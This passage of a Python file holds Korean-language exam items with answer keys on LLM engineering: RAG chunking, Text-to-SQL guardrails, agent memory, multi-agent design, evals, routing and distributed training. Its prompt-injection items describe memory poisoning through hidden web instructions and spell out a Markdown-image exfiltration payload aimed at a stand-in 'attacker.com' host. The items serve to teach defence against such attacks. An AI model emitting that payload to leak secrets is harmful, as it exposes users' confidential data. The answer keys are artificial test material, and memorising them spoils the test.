        "하이브리드 라우팅으로 인제스천 비용을 80% 이상 절감하면서 표 숫자 환각을 결정론적으로 걸러낼 수 있다.",
    ),
    _q(
        "layout-vlm-parsing-contextual-chunking",
        "architecture_tradeoff",
        4,
        "Parent-Child 계층 청킹에서 검색은 작은 Child 청크로, 생성 컨텍스트 전달은 큰 Parent 섹션(및 표 전체)으로 분리하는 이유를 정밀도와 문맥 완전성 관점에서 설명하라.",
        "임베딩은 텍스트가 짧고 주제가 단일할수록 검색 정밀도(Precision)가 높아지므로 Child로 검색하고, LLM 생성은 앞뒤 논리와 표 헤더 전체가 있어야 환각 없이 답할 수 있으므로 Parent를 제공한다.",
        ["Child 임베딩의 검색 정밀도 이점", "Parent 전달의 생성 문맥/표 완전성 이점"],
        "검색 단위와 생성 컨텍스트 단위를 분리하는 것이 고밀도 RAG의 핵심 원칙이다.",
    ),
    # 2. execution-guided-text-to-sql-cypher (4)
    _q(
        "execution-guided-text-to-sql-cypher",
        "short_answer",
        3,
        "Text-to-SQL에서 'Silent Semantic Error'가 무엇인지 정의하고, 이를 완화하기 위한 두 가지 아키텍처 장치를 제시하라.",
        "문법 오류 없이 실행되어 숫자를 반환하지만 잘못된 JOIN·NULL 필터·지표 정의 오류로 틀린 답을 내는 현상이다. Semantic Layer(공식 지표 매핑), AST/실행 결과 진단(빈 결과·전체 NULL 경고) 및 후보 다수결 투표로 완화한다.",
        ["문법 성공+의미 오류 정의", "Semantic Layer 또는 실행 진단/다수결 검증 제시"],
        "에러 없이 실행되었다는 사실은 정답을 보장하지 않는다.",
    ),
    _q(
        "execution-guided-text-to-sql-cypher",
        "multiple_choice",
        3,
        "그래프 DB용 Text-to-Cypher 쿼리 가드레일에서 반드시 차단해야 할 지수적 성능 장애 패턴은?",
        "상한 깊이가 없는 무제한 가변 길이 경로 탐색 `MATCH (a)-[*]-(b)`",
        ["무제한 가변 길이 경로 O(d^k) 폭발 이해"],
        "무제한 홉 탐색은 대형 그래프에서 즉각적인 메모리·CPU 고갈을 일으킨다.",
        options=[
            "상한 깊이가 없는 무제한 가변 길이 경로 탐색 `MATCH (a)-[*]-(b)`",
            "노드 라벨을 명시한 인덱스 조회",
            "결과 행 수를 제한하는 `LIMIT 50` 절",
            "단일 홉 방향성 관계 조회 `-[:DEPENDS_ON]->`",
        ],
    ),
    _q(
        "execution-guided-text-to-sql-cypher",
        "scenario",
        4,
        "테이블이 600개인 사내 데이터 웨어하우스에 자연어 분석 챗봇을 붙이려 한다. 프롬프트 직투입이 실패하는 이유와 4단계 안전 파이프라인을 설계하라.",
        "600개 DDL 직투입은 10만+ 토큰 지연과 유사 테이블 혼동을 유발한다. ① Schema/Value Linking으로 상위 5~8개 테이블+샘플 값 압축 → ② Semantic Layer 지표 매핑 → ③ AST 읽기 전용·LIMIT·EXPLAIN 비용 가드 → ④ 실행 에러/빈 결과 피드백 자기교정 루프로 구성한다.",
        ["Schema/Value Linking 압축", "AST 읽기 전용/비용 가드 및 실행 기반 자기교정"],
        "실행 피드백과 스키마 프루닝이 엔터프라이즈 NL2SQL의 성패를 가른다.",
    ),
    _q(
        "execution-guided-text-to-sql-cypher",
        "architecture_tradeoff",
        4,
        "공식 매출(KPI) 질의에서 자유 형식 Text-to-SQL 대신 Semantic Layer(Text-to-Metric)를 강제해야 하는 이유와 트레이드오프를 설명하라.",
        "자유 SQL은 환불·취소·세금 제외 조건이 질의마다 달라져 신뢰성이 붕괴한다. Semantic Layer는 자유도는 다소 줄어들지만 사내 공식 정의를 100% 일관되게 보장하고 팬아웃 조인 중복 집계를 차단한다.",
        ["KPI 정의 일관성 및 중복 집계 차단", "자유도 감소 대비 정확도/거버넌스 이득 트레이드오프"],
        "핵심 비즈니스 지표는 자유 생성이 아니라 검증된 시맨틱 계약으로 제한해야 한다.",
    ),
    # 3. context-compaction-agent-memory (4)
    _q(
        "context-compaction-agent-memory",
        "short_answer",
        3,
        "에이전트 장기 세션에서 매 턴마다 상단 대화를 요약해 덮어쓰는 Rolling Summary가 비용 측면에서 최악인 이유를 KV Prefix Caching 관점에서 설명하라.",
        "자기회귀 Causal Mask 특성상 프롬프트 상단 토큰이 1개라도 바뀌면 그 뒤의 모든 KV 캐시가 무효화되어 매 턴 100% Prefill을 재계산하게 된다.",
        ["Causal Mask로 인한 Prefix Cache 전체 무효화 설명", "임계점 도달 시 1회 스냅샷 Compaction 대안 제시"],
        "프리픽스 불변성을 지켜야 장문 에이전트 비용을 통제할 수 있다.",
    ),
    _q(
        "context-compaction-agent-memory",
        "multiple_choice",
        3,
        "에이전트 4계층 메모리 중 과거 사용자 선호가 변경되었을 때 단순 벡터 RAG Top-K 인출이 일으키는 대표적 문제와 해법은?",
        "옛 사실과 새 사실이 동시에 검색되어 모순을 일으키므로 Semantic 계층에서 동일 키의 구 사실을 `superseded`로 무효화한다",
        ["모순 사실 공존 문제와 Supersede 갱신 메커니즘 이해"],
        "단순 append-only 벡터 저장소는 시간이 지날수록 노후·상충 사실로 오염된다.",
        options=[
            "임베딩 차원을 4096으로 늘리면 옛 사실이 자동으로 사라진다",
            "옛 사실과 새 사실이 동시에 검색되어 모순을 일으키므로 Semantic 계층에서 동일 키의 구 사실을 `superseded`로 무효화한다",
            "과거 대화를 절대 저장하지 않는다",
            "Temperature를 0으로 설정하면 모순이 해결된다",
        ],
    ),
    _q(
        "context-compaction-agent-memory",
        "scenario",
        4,
        "60턴 이상 진행되는 코딩 에이전트가 컨텍스트 압축 후 수정 대상 파일 경로와 이전 실패 원인을 잊어버려 같은 버그를 반복한다. 무손실 Compaction 설계를 제시하라.",
        "자유 요약 대신 파일 경로·심볼명·확정된 제약·실패한 가설 목록을 구조화된 불변 앵커(Immutable Anchors) 슬롯에 고정하고, 오래된 원시 도구 로그만 임계 길이(예: 70%) 도달 시 1회 스냅샷 압축한다.",
        ["구조화된 불변 앵커 보존", "임계점 기반 스냅샷 압축"],
        "식별자와 실패 기록은 자유 문장 요약에서 가장 먼저 탈락하므로 별도 불변 슬롯으로 분리해야 한다.",
    ),
    _q(
        "context-compaction-agent-memory",
        "architecture_tradeoff",
        4,
        "비신뢰 웹 검색 결과를 자동으로 에이전트의 장기 Procedural(규칙/스킬) 메모리에 저장할 때의 보안 위험과 승격 게이트 설계를 논하라.",
        "웹페이지에 숨겨진 악성 지시가 장기 규칙으로 고착되는 Persistent Memory Poisoning이 발생한다. 외부 데이터 출처에 신뢰 태그를 붙이고, 사용자 명시 승인 또는 자동 테스트 검증을 통과한 항목만 장기 기억으로 승격시킨다.",
        ["Persistent Memory Poisoning 위험 명시", "신뢰 출처 태그 및 검증/승인 승격 게이트"],
        "장기 메모리는 미래의 모든 세션에 영향을 미치므로 쓰기 경계가 가장 엄격해야 한다.",
    ),
    # 4. subagent-isolation-multiagent-economics (4)
    _q(
        "subagent-isolation-multiagent-economics",
        "short_answer",
        3,
        "단일 단계 성공률이 0.90일 때 5단계 직렬 역할극 에이전트 체인의 전체 성공률은 얼마이며, 반대로 서브에이전트가 진짜 가치를 내는 두 가지 조건은 무엇인가?",
        "직렬 성공률은 0.90^5 = 59.05%로 급락한다. 서브에이전트가 정당화되는 조건은 ① 대량 탐색 노이즈로부터 부모 컨텍스트를 보호하는 컨텍스트 격리(Map-Reduce), ② 독립적 검증(Generator-Verifier) 구조이다.",
        ["0.90^5 ≈ 59% 정량 계산", "컨텍스트 격리 + 독립 Verifier 두 조건 제시"],
        "역할극 분할이 아니라 컨텍스트 격리와 검증이 멀티에이전트의 본질이다.",
    ),
    _q(
        "subagent-isolation-multiagent-economics",
        "multiple_choice",
        3,
        "병렬 코드 작성 서브에이전트를 운영할 때 동시 파일 쓰기 충돌과 Agentic Fork Bomb을 막기 위한 필수 제어 조합은?",
        "상호 배타적 경로 소유권(또는 독립 Git Worktree) + 최대 재귀 깊이·동시 워커 수·총 토큰 예산 하드 캡",
        ["작업공간/경로 격리와 예산/깊이 하드 캡 이해"],
        "오케스트레이터 레벨의 결정론적 거버넌스 없이는 병렬 에이전트가 충돌과 비용 폭주를 일으킨다.",
        options=[
            "모든 워커가 같은 파일을 자유롭게 덮어쓰도록 허용한다",
            "상호 배타적 경로 소유권(또는 독립 Git Worktree) + 최대 재귀 깊이·동시 워커 수·총 토큰 예산 하드 캡",
            "에이전트에게 '예산을 아껴 써라'고 프롬프트에만 적는다",
            "워커마다 다른 페르소나 이름을 부여한다",
        ],
    ),
    _q(
        "subagent-isolation-multiagent-economics",
        "scenario",
        4,
        "500개 파일 저장소에서 보안 취약점을 조사한 뒤 3개 독립 모듈을 수정해야 한다. 단일 에이전트 대신 어떤 하이브리드 서브에이전트 토폴로지를 설계하겠는가?",
        "1단계에서는 읽기 전용(inherit) 리서치 워커 3~4개를 병렬 Fan-out하여 파일 탐색 노이즈를 격리하고 구조화 요약만 코디네이터로 회수한다. 2단계에서는 3개 독립 모듈의 소유 경로를 상호 배타적으로 할당한 작성자 워커로 수정한 뒤 결정론적 테스트 Verifier를 실행한다.",
        ["읽기 전용 병렬 탐색 컨텍스트 격리", "상호 배타적 소유권 편집 + 결정론적 Verifier"],
        "탐색(Read)과 편집(Write)의 격리 전략을 구분해야 비용과 충돌을 모두 최소화한다.",
    ),
    _q(
        "subagent-isolation-multiagent-economics",
        "architecture_tradeoff",
        4,
        "단일 에이전트 성공률 0.85, 독립 Verifier 오류 탐지율 0.80일 때 1회 재시도 포함 Generator-Verifier의 이론 성공률을 계산하고, Verifier가 효과를 잃는 Echo Chamber 실패 모드를 설명하라.",
        "성공률은 0.85 + 0.15 * 0.80 * 0.85 = 95.2%이다. 단, Verifier가 생성기와 동일한 편향·동일 문맥을 공유하고 외부 결정론적 실행(테스트/컴파일러) 없이 텍스트만 검토하면 같은 오류를 그대로 통과시키는 Echo Chamber가 발생한다.",
        ["95.2% 정량 계산", "동일 편향/결정론적 근거 부재로 인한 Echo Chamber 설명"],
        "가장 강력한 Verifier는 또 다른 LLM이 아니라 컴파일러·단위 테스트·스키마 검증기다.",
    ),
    # 5. llm-app-trajectory-evals (4)
    _q(
        "llm-app-trajectory-evals",
        "short_answer",
        3,
        "LLM 앱 평가에서 Pass@5와 Pass^5의 수식 차이를 쓰고, 단일 성공률 p=0.85일 때 두 지표가 왜 정반대의 의사결정을 유도하는지 설명하라.",
        "Pass@5 = 1 - (1-0.85)^5 = 99.99%로 과장된 낙관을 주지만, 프로덕션 일관성을 뜻하는 Pass^5 = 0.85^5 = 44.37%에 불과해 고객 서비스 배포 시 절반 이상에서 일관성 장애가 발생한다.",
        ["Pass@5와 Pass^5 수식 및 99.99% vs 44.37% 비교", "프로덕션 일관성 의미 해석"],
        "실서비스 에이전트는 한 번 우연히 성공하는 능력보다 매번 일관되게 성공하는 신뢰도가 중요하다.",
    ),
    _q(
        "llm-app-trajectory-evals",
        "multiple_choice",
        3,
        "LLM-as-a-Judge 자동 평가기를 프로덕션 회귀 CI에 도입하기 전에 반드시 수행해야 하는 정렬 및 통계 보정 절차는?",
        "모호한 1~5점 척도를 이진(Pass/Fail) 루브릭으로 쪼개고 인간 라벨과 Cohen's kappa >= 0.7을 확인한 뒤 TPR/TNR 기반 Rogan-Gladen 편향 보정을 적용한다",
        ["이진 루브릭 + Cohen's kappa + TPR/TNR 편향 보정 이해"],
        "보정되지 않은 LLM Judge 점수는 실제 통과율을 체계적으로 왜곡한다.",
        options=[
            "1~10점 척도 15개 항목을 한 프롬프트에서 동시에 채점하게 한다",
            "모호한 1~5점 척도를 이진(Pass/Fail) 루브릭으로 쪼개고 인간 라벨과 Cohen's kappa >= 0.7을 확인한 뒤 TPR/TNR 기반 Rogan-Gladen 편향 보정을 적용한다",
            "생성 모델과 동일한 모델로 인간 검증 없이 자동 합격 처리한다",
            "실패 로그를 읽지 않고 합성 벤치마크만 돌린다",
        ],
    ),
    _q(
        "llm-app-trajectory-evals",
        "scenario",
        4,
        "팀이 RAG+도구 에이전트를 출시하려는데 '범용 평가 프레임워크 Faithfulness 0.88'만 믿고 있다. 첫 1주일 동안 실행할 에러 주도 평가 구축 로드맵을 제시하라.",
        "① 실제/파일럿 트레이스 100건을 직접 읽는 Open Coding으로 상위 5~7개 도메인 Failure Mode 분류표 작성 → ② 결정론적 코드 단언(스키마, 인용 ID, 도구 인자) 먼저 구축 → ③ 골든 궤적셋 + 인간 정렬 이진 Judge 보정 → ④ PR별 Pass^3 회귀 CI 게이트 연동.",
        ["실패 트레이스 Open Coding 우선", "결정론적 단언 + 이진 보정 Judge + CI 게이트"],
        "도메인 실패 로그를 직접 읽는 과정 없이 만든 지표는 현장의 장애를 잡지 못한다.",
    ),
    _q(
        "llm-app-trajectory-evals",
        "architecture_tradeoff",
        4,
        "에이전트 평가에서 최종 응답 텍스트만 채점하는 방식과 전체 Trajectory(도구 선택·인자·스텝 효율성)를 함께 평가하는 방식의 차이를 설명하라.",
        "최종 텍스트만 보면 우연히 맞았지만 불필요한 도구를 10번 호출하거나 잘못된 인자로 DB 부하를 준 결함을 놓친다. Trajectory 평가는 컴포넌트별 오류 귀인과 비용·지연 회귀를 정확히 분리해낸다.",
        ["우연한 정답 속 경로 결함/비용 낭비 탐지", "컴포넌트별 오류 원인 귀인 가능"],
        "궤적 단위 관측이 있어야 검색·도구·추론 중 어디가 고장 났는지 즉시 진단한다.",
    ),
    # 6. indirect-prompt-injection-guardrails (4)
    _q(
        "indirect-prompt-injection-guardrails",
        "short_answer",
        3,
        "AI 에이전트 보안에서 'Lethal Trifecta(치명적 삼중 조건)'를 구성하는 3가지 요소를 나열하고, 시스템 프롬프트 경고 문구만으로 방어가 불가능한 이유를 설명하라.",
        "① 비신뢰 외부 데이터 열람, ② 사적/기밀 데이터 접근, ③ 외부 통신/전송 도구 보유. 트랜스포머는 제어 지시와 외부 데이터를 동일 토큰 스트림으로 처리하므로 프롬프트 문구만으로는 ASR을 0%로 만들 수 없다.",
        ["Lethal Trifecta 3요소 정확 명시", "제어/데이터 동일 토큰 스트림 구조적 한계 설명"],
        "프롬프트 인젝션 방어는 프롬프트 엔지니어링이 아니라 권한 아키텍처 문제다.",
    ),
    _q(
        "indirect-prompt-injection-guardrails",
        "multiple_choice",
        3,
        "에이전트에 외부 HTTP 도구 권한이 전혀 없더라도 채팅 UI가 외부 URL의 Markdown 이미지를 자동 렌더링할 때 발생할 수 있는 공격 경로는?",
        "공격자가 주입한 `![](https://attacker.com/?secret=...)` 이미지 태그가 브라우저 요청을 유발해 기밀을 유출(Covert Exfiltration)한다",
        ["Markdown 이미지 렌더링을 통한 무도구 데이터 유출 이해"],
        "UI 렌더링 계층까지 Egress Sink로 간주하고 외부 이미지 URL을 차단/화이트리스트해야 한다.",
        options=[
            "GPU 온도가 올라간다",
            "공격자가 주입한 `![](https://attacker.com/?secret=...)` 이미지 태그가 브라우저 요청을 유발해 기밀을 유출(Covert Exfiltration)한다",
            "토크나이저 어휘 사전이 삭제된다",
            "KV 캐시 크기가 0이 된다",
        ],
    ),
    _q(
        "indirect-prompt-injection-guardrails",
        "scenario",
        4,
        "외부 이메일과 첨부 PDF를 요약해 사내 슬랙·이메일로 회신하는 업무 에이전트를 안전하게 설계하라.",
        "비신뢰 이메일/PDF 열람 시 세션을 Tainted 상태로 표시하고, Quarantined LLM이 엄격한 원시 타입 스키마로만 필드를 추출하게 하며, 실제 슬랙/이메일 발송(Sink)은 초안(Draft) 생성까지만 허용하고 사용자 명시적 승인(Class C) 없이는 결정론적 게이트에서 차단한다.",
        ["Taint Tracking 또는 Dual-LLM 격리", "외부 전송 Sink의 결정론적 인간 승인 게이트"],
        "Lethal Trifecta 중 외부 자동 전송 고리를 결정론적으로 끊는 것이 핵심이다.",
    ),
    _q(
        "indirect-prompt-injection-guardrails",
        "architecture_tradeoff",
        4,
        "CaMeL/Dual-LLM 패턴에서 Quarantined LLM의 출력 스키마를 자유 텍스트 대신 정수·날짜·열거형 등 원시 타입으로 강제할 때 얻는 보안 이득과 표현력 트레이드오프를 논하라.",
        "자유 텍스트를 Privileged LLM에 넘기면 2차 프롬프트 인젝션 경로가 남지만, 원시 타입으로 제약하면 제어 흐름 오염을 구조적으로 차단한다. 대신 자유로운 뉘앙스 요약이 필요한 작업은 사용자에게 직접 렌더링(외부 링크·이미지 차단)하고 제어 플래너에는 넘기지 않는 방식으로 보완한다.",
        ["2차 인젝션 차단 원리", "표현력 제약과 우회 설계(플래너 비주입) 제시"],
        "데이터 흐름이 제어 흐름으로 넘어가는 경계를 좁힐수록 보안 보증이 강해진다.",
    ),
    # 7. model-routing-data-flywheel (4)
    _q(
        "model-routing-data-flywheel",
        "short_answer",
        3,
        "Model Cascading의 운영 로그가 자연스럽게 고품질 DPO(선호도 정렬) 데이터셋을 생성하는 메커니즘을 설명하라.",
        "소형 모델이 검증기에 실패해 대형 모델로 에스컬레이션되어 통과한 케이스는 동일 프롬프트에 대해 (chosen=대형 모델 성공 출력, rejected=소형 모델 실패 출력) 쌍을 추가 라벨링 비용 없이 자동으로 제공한다.",
        ["에스컬레이션 로그에서 chosen/rejected 쌍 자동 추출 이해", "검증기 통과 조건 명시"],
        "Cascading은 비용 절감 장치인 동시에 최고의 On-distribution DPO 데이터 수집기다.",
    ),
    _q(
        "model-routing-data-flywheel",
        "multiple_choice",
        3,
        "프로덕션 트레이스로 소형 모델을 주기적으로 파인튜닝(데이터 플라이휠)할 때 Catastrophic Forgetting을 막기 위한 핵심 장치는?",
        "학습 배치에 15% 이상의 일반 능력 회귀 앵커(Replay Buffer) 데이터를 혼합하고 배포 전 Pass^3 회귀 게이트를 통과시킨다",
        ["Replay Buffer 혼합과 회귀 게이트 이해"],
        "도메인 데이터만 편식 학습하면 기본 지시 수행·안전 정렬 능력이 급격히 망가진다.",
        options=[
            "학습률을 10배 높여 빠르게 수렴시킨다",
            "학습 배치에 15% 이상의 일반 능력 회귀 앵커(Replay Buffer) 데이터를 혼합하고 배포 전 Pass^3 회귀 게이트를 통과시킨다",
            "검증 없이 소형 모델 자신의 출력을 그대로 재학습한다",
            "중복 샘플을 5배 복제해 암기시킨다",
        ],
    ),
    _q(
        "model-routing-data-flywheel",
        "scenario",
        4,
        "일일 10만 건 API 호출 중 75%가 단순 분류·추출이고 월 API 비용이 과다하다. 프롬프트 → 라우팅 → 증류로 이어지는 단계적 비용 최적화 계획을 수립하라.",
        "① 골든 평가셋 구축 및 DSPy로 프롬프트 최적화 → ② 8B 로컬 모델 + 대형 모델 Cascading 도입으로 75% 트래픽을 소형 모델로 전환해 비용 70% 절감 → ③ 에스컬레이션 성공 로그 1,000건 이상 축적 후 PII 제거·중복 제거·Replay 15% 혼합해 LoRA SFT/DPO 학습 및 Multi-LoRA 배포.",
        ["평가셋→DSPy→Cascading→SFT/DPO 단계적 순서", "PII 제거/Replay/Multi-LoRA 운영 디테일"],
        "데이터 규모와 평가 성숙도에 맞춰 단계적으로 최적화해야 유지보수 부채를 피한다.",
    ),
    _q(
        "model-routing-data-flywheel",
        "architecture_tradeoff",
        4,
        "4개 특화 태스크에 대해 8B 풀 파인튜닝 모델 4벌을 띄우는 방식과 단일 8B 베이스 + Multi-LoRA 서빙의 VRAM·운영 트레이드오프를 정량 비교하라.",
        "풀 모델 4벌은 FP16 기준 64GB VRAM을 점유하지만, 단일 베이스(16GB) + Rank-16 LoRA 4개(약 320MB)는 약 16.3GB로 VRAM을 75% 절감하고 어댑터 핫스왑이 가능하다. 단, 단일 베이스를 공유하므로 베이스 모델 교체 시 어댑터 재학습이 필요하다.",
        ["64GB vs ~16.3GB 정량 비교", "핫스왑 이점 및 베이스 종속성 트레이드오프"],
        "Multi-LoRA는 다중 도메인 파인튜닝 서빙의 GPU 집적도를 극대화한다.",
    ),
    # 8. distributed-training-4d-parallelism (4)
    _q(
        "distributed-training-4d-parallelism",
        "short_answer",
        3,
        "70B 모델을 Mixed Precision AdamW로 학습할 때 필요한 정적 메모리(활성화 제외)를 계산하고, Tensor Parallelism(TP)을 반드시 단일 노드 NVLink(t<=8) 안에 제한해야 하는 이유를 설명하라.",
        "파라미터당 16바이트(BF16 가중치2+그래디언트2+FP32 마스터4+모멘트8)이므로 70B * 16 = 1,120GB가 필요하다. TP는 매 레이어 Forward/Backward마다 동기적 All-Reduce를 2회 수행하므로 노드 간 InfiniBand(50GB/s)로 넘어가면 통신 지연이 GPU 연산을 압도해 MFU가 붕괴한다.",
        ["16바이트/파라미터 → 1,120GB 정량 계산", "매 레이어 동기 All-Reduce로 인한 NVLink 제약 설명"],
        "병렬화 축 배치의 제1원칙은 통신 빈도와 인터커넥트 대역폭의 정렬이다.",
    ),
    _q(
        "distributed-training-4d-parallelism",
        "multiple_choice",
        3,
        "장문 시퀀스 학습 시 연산량(FLOPs) 오버헤드를 5% 미만으로 유지하면서 활성화 메모리를 65% 이상 줄이는 표준 기법은?",
        "Selective Activation Checkpointing (Softmax·LayerNorm·Dropout 등 메모리 대비 연산량이 작은 연산만 재계산하고 대형 MatMul 출력은 보존)",
        ["Selective Activation Checkpointing 원리 이해"],
        "Full Checkpointing(+33% FLOPs) 대비 훨씬 적은 연산 비용으로 OOM을 해소한다.",
        options=[
            "배치 크기를 10배 늘린다",
            "Selective Activation Checkpointing (Softmax·LayerNorm·Dropout 등 메모리 대비 연산량이 작은 연산만 재계산하고 대형 MatMul 출력은 보존)",
            "모든 가중치를 CPU RAM에 고정하고 매 토큰마다 PCIe로 복사한다",
            "Tensor Parallelism을 64개 노드 간 이더넷으로 확장한다",
        ],
    ),
    _q(
        "distributed-training-4d-parallelism",
        "scenario",
        4,
        "노드당 H100 8장(노드 내 NVLink 900GB/s, 노드 간 IB 50GB/s)으로 구성된 8노드(총 64 GPU) 클러스터에서 70B 32K 장문 모델을 학습하려 한다. 4D 병렬화 배치 전략을 제안하라.",
        "노드 내부 8장은 TP=8(+Sequence Parallelism)로 묶어 고속 NVLink를 활용하고, 노드 간 8개 축은 FSDP(ZeRO-3) 또는 PP=2 + DP=4로 분할하며, 32K 장문 활성화 병목은 Selective Activation Checkpointing과 필요 시 Context Parallelism(CP=2)으로 분산한다.",
        ["노드 내 TP<=8 + SP 배치", "노드 간 FSDP/PP + 장문 CP/Selective Checkpointing 조합"],
        "클러스터 물리 토폴로지(8 GPU/노드)에 정확히 맞춰 병렬화 축을 매핑해야 MFU 45%+를 달성한다.",
    ),
    _q(
        "distributed-training-4d-parallelism",
        "architecture_tradeoff",
        4,
        "Pipeline Parallelism(PP)에서 1F1B 스케줄의 버블 비율 공식을 제시하고, 마이크로배치 수 m을 늘렸을 때 버블 감소와 활성화/수렴성 간 트레이드오프를 설명하라.",
        "버블 비율은 (p-1)/(m+p-1)이다. 마이크로배치 수 m을 크게 늘리면(m >> p) 파이프라인 버블이 급감하지만, 글로벌 배치 크기가 과도하게 커져 학습 수렴 효율(Critical Batch Size 초과)이 떨어지거나 스텝당 지연이 늘어날 수 있다.",
        ["(p-1)/(m+p-1) 공식 정확 제시", "버블 감소 vs 글로벌 배치 수렴성/메모리 트레이드오프"],
        "PP 버블을 줄이기 위해 Interleaved 1F1B나 Zero-Bubble 스케줄링이 함께 활용된다.",
    ),
]
